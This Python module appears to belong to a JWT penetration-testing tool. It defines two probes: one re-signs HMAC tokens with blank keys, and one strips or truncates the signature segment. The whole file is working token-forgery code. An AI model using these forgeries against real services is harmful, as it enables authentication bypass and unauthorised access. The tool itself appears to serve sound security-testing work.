"""Extra real-world probes beyond the 8 labs."""
from __future__ import annotations

from ..jwt_codec import JWT, json_b64
from .base import Attack, Candidate, Context


class EmptySecret(Attack):
    """HS* signed with an empty / blank secret."""
    name = "empty-secret"
    description = "HMAC with empty/blank/'secret' keys."

    def applicable(self, jwt: JWT, ctx: Context) -> bool:
        return jwt.alg.upper().startswith("HS")

    def forge(self, jwt: JWT, ctx: Context) -> list[Candidate]:
        # ONLY genuinely blank keys — dictionary words are the weak-secret
        # cracker's job, and overlapping them here causes double-reporting.
        payload = self._payload(jwt, ctx)
        out = []
        for key, label in ((b"", "empty"), (b" ", "single space")):
            forged = JWT(header=dict(jwt.header), payload=dict(payload))
            out.append(Candidate(forged.resign(alg=jwt.alg, key=key),
                                 attack=self.name, note=f"key={label}"))
        return out


class SignatureStripping(Attack):
    """Truncated / stripped signature probes."""
    name = "signature-strip"
    description = "Empty or truncated signature segments."

    def applicable(self, jwt: JWT, ctx: Context) -> bool:
        return True

    def forge(self, jwt: JWT, ctx: Context) -> list[Candidate]:
        payload = self._payload(jwt, ctx)
        h, p = json_b64(jwt.header), json_b64(payload)
        return [
            Candidate(f"{h}.{p}.", attack=self.name, note="empty signature, trailing dot"),
            Candidate(f"{h}.{p}", attack=self.name, note="signature segment removed"),
        ]
